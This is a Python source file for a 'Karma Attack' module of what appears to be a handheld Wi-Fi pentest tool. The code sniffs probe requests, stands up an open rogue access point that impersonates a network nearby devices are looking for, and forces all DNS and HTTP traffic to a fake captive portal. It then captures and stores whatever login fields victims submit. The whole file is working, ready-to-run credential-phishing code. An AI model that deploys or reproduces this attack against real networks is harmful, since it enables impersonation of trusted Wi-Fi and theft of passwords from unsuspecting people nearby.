"""
Karma Attack — probe-driven rogue AP with captive portal.

Flow:
  1. Monitor mode: sniff probe requests, rank SSIDs by frequency
  2. User selects top SSID → launch hostapd (open AP) + dnsmasq (DHCP/DNS)
  3. iptables redirects all HTTP to embedded captive portal
  4. Credentials captured and stored via HAL storage

All subprocess calls go through hal.sys_exec(argv[]) — no shell=True ever.
Config files written to /tmp/flint_karma/ (cleaned up on deinit).
"""
from __future__ import annotations

import http.server
import json
import threading
import urllib.parse
from datetime import datetime, timezone
from pathlib import Path
from typing import Any

from PIL import Image

from flint.core.dependency import Dependency
from flint.core.nav_mixin import NavigationMixin
from flint.core.tool import flint_tool
from flint.display.config import ScaledDraw
from flint.display.config import _default_font
from flint.display.theme import (
    ERROR,
    INFO,
    STONE_700,
    SUCCESS,
    WARNING,
)
from flint.ui.theme import Theme
from flint.ui.key_hints import HINT_H, render_key_hints
from flint.ui.screens.param_screen import ParamDef, ParamScreen
from flint.ui.widgets import ScrollableTable

_ASSETS_DIR = Path(__file__).parent / "assets"


def _load_templates() -> dict[str, str]:
    return {
        p.stem: p.read_text(encoding="utf-8")
        for p in sorted(_ASSETS_DIR.glob("*.html"))
    }


_TEMPLATES: dict[str, str] = _load_templates()
_TEMPLATE_KEYS = list(_TEMPLATES.keys())

_SUCCESS_PAGE = (
    "<!DOCTYPE html><html><body>"
    "<h2>Connected!</h2><p>You are now connected.</p>"
    "</body></html>"
)

_GATEWAY_IP = "10.0.88.1"
_DHCP_START = "10.0.88.10"
_DHCP_END = "10.0.88.250"
_TMP_DIR = "/tmp/flint_karma"
_HOSTAPD_CONF = f"{_TMP_DIR}/hostapd.conf"
_DNSMASQ_CONF = f"{_TMP_DIR}/dnsmasq.conf"

_HEADER_H = 18
_PAD_X = 4
_PAD_Y = 2
_ROW_H = 14
_ROWS_VISIBLE = 8


class _PortalHandler(http.server.BaseHTTPRequestHandler):
    portal_html: str = ""
    capture_cb: Any = None

    def log_message(self, fmt: str, *args: object) -> None:
        pass

    def _send_html(self, body: str, code: int = 200) -> None:
        encoded = body.encode()
        self.send_response(code)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(encoded)))
        self.end_headers()
        self.wfile.write(encoded)

    def do_GET(self) -> None:  # noqa: N802
        captive_paths = {
            "/generate_204", "/gen_204", "/hotspot-detect.html",
            "/ncsi.txt", "/connecttest.txt", "/redirect",
            "/success.txt", "/canonical.html",
        }
        if self.path in captive_paths:
            self.send_response(302)
            self.send_header("Location", f"http://{_GATEWAY_IP}/")
            self.end_headers()
            return
        self._send_html(self.__class__.portal_html)

    def do_POST(self) -> None:  # noqa: N802
        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length).decode(errors="replace")
        fields = dict(urllib.parse.parse_qsl(body))
        cb = self.__class__.capture_cb
        if cb is not None:
            cb(self.client_address[0], fields)
        self._send_html(_SUCCESS_PAGE)


@flint_tool
class KarmaTool(NavigationMixin):
    id = "karma"
    name = "Karma Attack"
    category = "WiFi"
    icon = chr(0xF0E7)  # fa-bolt
    dependencies = [
        Dependency(name="hostapd", required=True),
        Dependency(name="dnsmasq", required=True),
    ]

    def __init__(self) -> None:
        self._lock = threading.Lock()
        self._probes: dict[str, int] = {}       # ssid → count
        self._monitoring = False
        self._ap_running = False
        self._active_ssid: str | None = None
        self._credentials: list[dict] = []
        self._error: str | None = None
        self._ctx: Any = None
        self._http_server: http.server.HTTPServer | None = None

        self._param_screen: ParamScreen | None = None
        self._iface = "wlan0"
        self._template = _TEMPLATE_KEYS[0] if _TEMPLATE_KEYS else "google"

        self._selected_idx = 0
        self._attack_tab = 0       # 0=status, 1=creds table
        self._creds_scroll = 0

        self._table = ScrollableTable(
            columns=["SSID", "Probes"],
            col_widths=[220, 88],
        )

    # ------------------------------------------------------------------
    # Tool contract
    # ------------------------------------------------------------------

    def init(self, ctx: Any) -> None:
        self._ctx = ctx
        self._error = None
        self._nav_init("CONFIG")
        self._selected_idx = 0
        self._attack_tab = 0
        self._creds_scroll = 0

        ifaces = ctx.hal.sys_net_interfaces() or ["wlan0"]
        default_iface = self._iface if self._iface in ifaces else ifaces[0]

        self._param_screen = ParamScreen(
            title="Karma Attack",
            params=[
                ParamDef(key="iface", label="Iface", type="iface",
                         default=default_iface, choices=ifaces),
                ParamDef(key="template", label="Portal", type="enum",
                         default=self._template, choices=_TEMPLATE_KEYS or ["default"]),
            ],
        )

    def deinit(self, ctx: Any) -> None:
        self._monitoring = False
        self._stop_ap()

    def render(self, draw: ScaledDraw, img: Image.Image, theme=None) -> None:
        _t = theme or Theme()
        draw.rectangle([(0, 0), (img.width, img.height)], fill=_t.bg)
        if self.current_view == "CONFIG":
            self._render_config(draw, img, _t)
        elif self.current_view == "PROBES":
            self._render_probes(draw, img, _t)
        else:
            self._render_attack(draw, img, _t)

    def on_key(self, ctx: Any, key: str) -> str | None:
        if self.current_view == "CONFIG":
            return self._on_key_config(ctx, key)
        elif self.current_view == "PROBES":
            return self._on_key_probes(ctx, key)
        else:
            return self._on_key_attack(ctx, key)

    # ------------------------------------------------------------------
    # CONFIG
    # ------------------------------------------------------------------

    def _on_key_config(self, ctx: Any, key: str) -> str | None:
        if self._param_screen is None:
            return None
        result = self._param_screen.on_key(key)
        if result == "RUN":
            v = self._param_screen.values
            self._iface = str(v["iface"])
            self._template = str(v["template"])
            self._probes.clear()
            self._credentials = []
            self._error = None
            self._nav_push("PROBES")
            self._selected_idx = 0
        elif result == "BACK" or key == "BACK":
            return self._nav_pop()
        return None

    def _render_config(self, draw: ScaledDraw, img: Image.Image, _t: Theme) -> None:
        if self._error:
            font = _default_font(_t.font_size_xs)
            self._render_header(draw, img, "KARMA ATTACK", _t)
            y = _HEADER_H + _PAD_Y + 4
            draw.text((_PAD_X, y), f"ERR: {self._error[:44]}", fill=ERROR, font=font)
            render_key_hints(draw, img, [("OK", "Retry"), ("BACK", "Exit")], text_color=_t.muted)
            return
        if self._param_screen is not None:
            self._param_screen.render(draw, img, _t)

    # ------------------------------------------------------------------
    # PROBES
    # ------------------------------------------------------------------

    def _on_key_probes(self, ctx: Any, key: str) -> str | None:
        if key in ("KEY1", "TAB"):
            self._toggle_monitoring()
        elif key == "UP":
            self._selected_idx = max(0, self._selected_idx - 1)
            self._table.on_key("UP")
        elif key == "DOWN":
            with self._lock:
                max_idx = max(0, len(self._probes) - 1)
            self._selected_idx = min(self._selected_idx + 1, max_idx)
            self._table.on_key("DOWN")
        elif key == "OK":
            ssids = self._sorted_ssids()
            if ssids:
                idx = min(self._selected_idx, len(ssids) - 1)
                target = ssids[idx][0]
                self._active_ssid = target
                self._monitoring = False
                self._error = None
                self._nav_push("ATTACK")
                self._attack_tab = 0
                threading.Thread(target=self._start_ap, args=(target,), daemon=True).start()
        elif key == "BACK":
            self._nav_pop()
        return None

    def _render_probes(self, draw: ScaledDraw, img: Image.Image, _t: Theme) -> None:
        font_sm = _default_font(_t.font_size_sm)
        font_xs = _default_font(_t.font_size_xs)

        self._render_header(draw, img, "KARMA — PROBES", _t)

        with self._lock:
            monitoring = self._monitoring

        status_color = INFO if monitoring else _t.muted
        status = "MONITORING" if monitoring else "IDLE"
        draw.text((img.width - 80, 4), status, fill=status_color, font=font_sm)

        content_top = _HEADER_H + _PAD_Y
        content_bottom = img.height - HINT_H - _PAD_Y

        ssids = self._sorted_ssids()
        if not ssids:
            msg = "Scanning..." if monitoring else "TAB: start monitor"
            color = WARNING if monitoring else _t.muted
            draw.text((_PAD_X, content_top + 20), msg, fill=color, font=font_xs)
        else:
            self._refresh_table()
            rect = (0, content_top, img.width, content_bottom)
            self._table.render(draw, img, rect)

        if monitoring:
            hints = [("TAB", "Stop"), ("OK", "Launch AP"), ("▲▼", "Select")]
        else:
            hints = [("TAB", "Monitor"), ("OK", "Launch AP"), ("BACK", "Back")]
        render_key_hints(draw, img, hints, text_color=_t.muted)

    # ------------------------------------------------------------------
    # ATTACK
    # ------------------------------------------------------------------

    def _on_key_attack(self, ctx: Any, key: str) -> str | None:
        if key == "OK":
            self._ap_running = False
            self._stop_ap()
            self._nav_pop()
        elif key == "RIGHT":
            self._attack_tab = (self._attack_tab + 1) % 2
        elif key == "LEFT":
            self._attack_tab = (self._attack_tab - 1) % 2
        elif key == "BACK":
            self._ap_running = False
            self._stop_ap()
            self._nav_pop()
        elif key == "DOWN" and self._attack_tab == 1:
            with self._lock:
                max_offset = max(0, len(self._credentials) - 1)
            self._creds_scroll = min(self._creds_scroll + 1, max_offset)
        elif key == "UP" and self._attack_tab == 1:
            self._creds_scroll = max(0, self._creds_scroll - 1)
        return None

    def _render_attack(self, draw: ScaledDraw, img: Image.Image, _t: Theme) -> None:
        if self._attack_tab == 0:
            self._render_attack_status(draw, img, _t)
        else:
            self._render_creds_table(draw, img, _t)

    def _render_attack_status(self, draw: ScaledDraw, img: Image.Image, _t: Theme) -> None:
        font_sm = _default_font(_t.font_size_sm)
        font_xs = _default_font(_t.font_size_xs)
        tab_indicator = "●○" if self._attack_tab == 0 else "○●"
        self._render_header(draw, img, f"KARMA — AP {tab_indicator}", _t)

        y = _HEADER_H + _PAD_Y + 4
        ap_color = SUCCESS if self._ap_running else ERROR
        ap_text = "RUNNING" if self._ap_running else "STOPPED"
        draw.text((_PAD_X, y), f"Status: {ap_text}", fill=ap_color, font=font_sm)
        y += _ROW_H

        ssid_label = self._active_ssid or "—"
        draw.text((_PAD_X, y), f"SSID:   {ssid_label}", fill=_t.fg, font=font_xs)
        y += _ROW_H

        draw.text((_PAD_X, y), f"Portal: {self._template}", fill=_t.muted, font=font_xs)
        y += _ROW_H

        with self._lock:
            cred_count = len(self._credentials)
            last = self._credentials[-1] if self._credentials else None

        cred_color = WARNING if cred_count else _t.muted
        draw.text((_PAD_X, y), f"Creds:  {cred_count}", fill=cred_color, font=font_xs)
        y += _ROW_H

        if last:
            draw.line([(_PAD_X, y), (img.width - _PAD_X, y)], fill=STONE_700)
            y += 4
            first_field = next(iter(last["fields"].items()), ("?", "?"))
            val_str = str(first_field[1])[:28]
            draw.text((_PAD_X, y), f"{first_field[0]}: {val_str}", fill=WARNING, font=font_xs)

        if self._error:
            draw.text((_PAD_X, img.height - HINT_H - _ROW_H - 2),
                      f"ERR: {self._error[:40]}", fill=ERROR, font=font_xs)

        render_key_hints(draw, img, [("OK", "Stop AP"), ("◄ ►", "Screens")], text_color=_t.muted)

    def _render_creds_table(self, draw: ScaledDraw, img: Image.Image, _t: Theme) -> None:
        font_xs = _default_font(_t.font_size_xs)
        tab_indicator = "○●"
        self._render_header(draw, img, f"KARMA — CREDS {tab_indicator}", _t)

        content_y = _HEADER_H
        content_h = img.height - _HEADER_H - HINT_H

        draw.rectangle([0, content_y, img.width, content_y + _ROW_H], fill=_t.status_bg)
        draw.text((_PAD_X, content_y + 2), "IP", fill=_t.muted, font=font_xs)
        draw.text((84, content_y + 2), "FIELD", fill=_t.muted, font=font_xs)
        draw.text((164, content_y + 2), "VALUE", fill=_t.muted, font=font_xs)
        content_y += _ROW_H

        with self._lock:
            creds = list(self._credentials)

        rows: list[tuple[str, str, str]] = []
        for entry in creds:
            ip = entry["ip"]
            for k, v in entry["fields"].items():
                rows.append((ip, k[:10], str(v)[:18]))

        max_rows = max(1, (content_h - _ROW_H) // _ROW_H)
        visible = rows[self._creds_scroll: self._creds_scroll + max_rows]

        from flint.display.theme import BG_ELEVATED
        for i, (ip, field, val) in enumerate(visible):
            ry = content_y + i * _ROW_H
            bg = BG_ELEVATED if i % 2 == 0 else _t.status_bg
            draw.rectangle([0, ry, img.width - 3, ry + _ROW_H - 1], fill=bg)
            draw.text((_PAD_X, ry + 2), ip, fill=_t.fg, font=font_xs)
            draw.text((84, ry + 2), field, fill=_t.fg, font=font_xs)
            draw.text((164, ry + 2), val, fill=WARNING, font=font_xs)

        if not rows:
            draw.text((_PAD_X, content_y + 6), "No credentials yet.", fill=_t.muted, font=font_xs)

        render_key_hints(draw, img, [("◄ ►", "Screens"), ("▲▼", "Scroll")], text_color=_t.muted)

    # ------------------------------------------------------------------
    # Shared header
    # ------------------------------------------------------------------

    def _render_header(self, draw: ScaledDraw, img: Image.Image, title: str, _t: Theme) -> None:
        font = _default_font(_t.font_size_sm)
        draw.rectangle([(0, 0), (img.width, _HEADER_H)], fill=_t.status_bg)
        draw.text((_PAD_X, 3), title, fill=_t.accent, font=font)
        draw.line([(0, _HEADER_H), (img.width, _HEADER_H)], fill=_t.muted)

    # ------------------------------------------------------------------
    # Probe collection
    # ------------------------------------------------------------------

    def _toggle_monitoring(self) -> None:
        if self._monitoring:
            self._monitoring = False
        else:
            self._monitoring = True
            self._error = None
            threading.Thread(target=self._sniff_worker, daemon=True).start()

    def _sniff_worker(self) -> None:
        mon_iface = None
        try:
            mon_iface = self._ctx.hal.wifi_monitor_mode(self._iface)
            self._ctx.hal.wifi_sniff_probes(mon_iface, self._on_probe, lambda: not self._monitoring)
        except Exception as e:
            self._error = str(e)[:48]
        finally:
            self._monitoring = False
            if mon_iface is not None:
                try:
                    self._ctx.hal.wifi_disable_monitor_mode(mon_iface)
                except Exception:
                    pass

    def _on_probe(self, mac: str, ssid: str, rssi: "int | None") -> None:
        if not ssid or ssid == "Broadcast":
            return
        with self._lock:
            self._probes[ssid] = self._probes.get(ssid, 0) + 1

    def _sorted_ssids(self) -> list[tuple[str, int]]:
        with self._lock:
            items = list(self._probes.items())
        items.sort(key=lambda x: x[1], reverse=True)
        return items

    def _refresh_table(self) -> None:
        ssids = self._sorted_ssids()
        self._table.rows = [
            [ssid[:28], str(count)]
            for ssid, count in ssids
        ]

    # ------------------------------------------------------------------
    # AP lifecycle (runs in worker thread)
    # ------------------------------------------------------------------

    def _start_ap(self, ssid: str) -> None:
        try:
            self._setup_network(ssid)
            self._run_http_server()
        except Exception as exc:
            self._error = str(exc)[:60]
        finally:
            self._ap_running = False

    def _setup_network(self, ssid: str) -> None:
        hal = self._ctx.hal
        hal.sys_exec(["mkdir", "-p", _TMP_DIR])

        hostapd_conf = (
            f"interface={self._iface}\n"
            f"driver=nl80211\n"
            f"ssid={ssid}\n"
            "hw_mode=g\nchannel=6\nmacaddr_acl=0\nauth_algs=1\nignore_broadcast_ssid=0\n"
        )
        with open(_HOSTAPD_CONF, "w") as fh:
            fh.write(hostapd_conf)

        dnsmasq_conf = (
            f"interface={self._iface}\n"
            f"dhcp-range={_DHCP_START},{_DHCP_END},255.255.255.0,12h\n"
            f"dhcp-option=3,{_GATEWAY_IP}\n"
            f"dhcp-option=6,{_GATEWAY_IP}\n"
            f"address=/#/{_GATEWAY_IP}\n"
            "no-resolv\nno-poll\n"
        )
        with open(_DNSMASQ_CONF, "w") as fh:
            fh.write(dnsmasq_conf)

        hal.sys_exec(["ip", "link", "set", self._iface, "up"])
        hal.sys_exec(["ip", "addr", "flush", "dev", self._iface])
        hal.sys_exec(["ip", "addr", "add", f"{_GATEWAY_IP}/24", "dev", self._iface])

        code, out = hal.sys_exec(["hostapd", "-B", _HOSTAPD_CONF])
        if code != 0:
            raise RuntimeError(f"hostapd failed: {out[:80]}")

        code, out = hal.sys_exec([
            "dnsmasq", f"--conf-file={_DNSMASQ_CONF}",
            f"--pid-file={_TMP_DIR}/dnsmasq.pid",
        ])
        if code != 0:
            raise RuntimeError(f"dnsmasq failed: {out[:80]}")

        hal.sys_exec(["iptables", "-t", "nat", "-F"])
        hal.sys_exec([
            "iptables", "-t", "nat", "-A", "PREROUTING",
            "-i", self._iface, "-p", "tcp", "--dport", "80",
            "-j", "DNAT", "--to-destination", f"{_GATEWAY_IP}:80",
        ])
        hal.sys_exec([
            "iptables", "-t", "nat", "-A", "PREROUTING",
            "-i", self._iface, "-p", "udp", "--dport", "53",
            "-j", "DNAT", "--to-destination", f"{_GATEWAY_IP}:53",
        ])
        hal.sys_exec(["iptables", "-t", "nat", "-A", "POSTROUTING", "-j", "MASQUERADE"])

        self._ap_running = True

    def _run_http_server(self) -> None:
        portal_html = _TEMPLATES.get(self._template, next(iter(_TEMPLATES.values()), ""))

        class _Handler(_PortalHandler):
            pass

        _Handler.portal_html = portal_html
        _Handler.capture_cb = self._capture_credential

        try:
            self._http_server = http.server.HTTPServer(("0.0.0.0", 80), _Handler)
        except PermissionError:
            self._http_server = http.server.HTTPServer(("0.0.0.0", 8080), _Handler)

        self._http_server.timeout = 0.5
        while self._ap_running:
            self._http_server.handle_request()

    def _stop_ap(self) -> None:
        self._ap_running = False

        if self._http_server is not None:
            try:
                self._http_server.server_close()
            except Exception:
                pass
            self._http_server = None

        if self._ctx is None:
            return

        hal = self._ctx.hal
        hal.sys_exec(["pkill", "-f", "hostapd"])
        hal.sys_exec(["pkill", "-f", "dnsmasq"])
        hal.sys_exec(["iptables", "-t", "nat", "-F"])
        hal.sys_exec(["ip", "addr", "flush", "dev", self._iface])

        try:
            import os
            for fname in (_HOSTAPD_CONF, _DNSMASQ_CONF):
                try:
                    os.remove(fname)
                except OSError:
                    pass
        except Exception:
            pass

    # ------------------------------------------------------------------
    # Credential capture (called from HTTP handler thread)
    # ------------------------------------------------------------------

    def _capture_credential(self, ip: str, fields: dict) -> None:
        entry = {
            "timestamp": datetime.now(timezone.utc).isoformat(),
            "ip": ip,
            "fields": fields,
        }
        with self._lock:
            self._credentials.append(entry)
        if self._ctx is not None:
            key = f"cred_{len(self._credentials)}"
            self._ctx.hal.storage_set(self._ctx, self.id, key, json.dumps(entry))
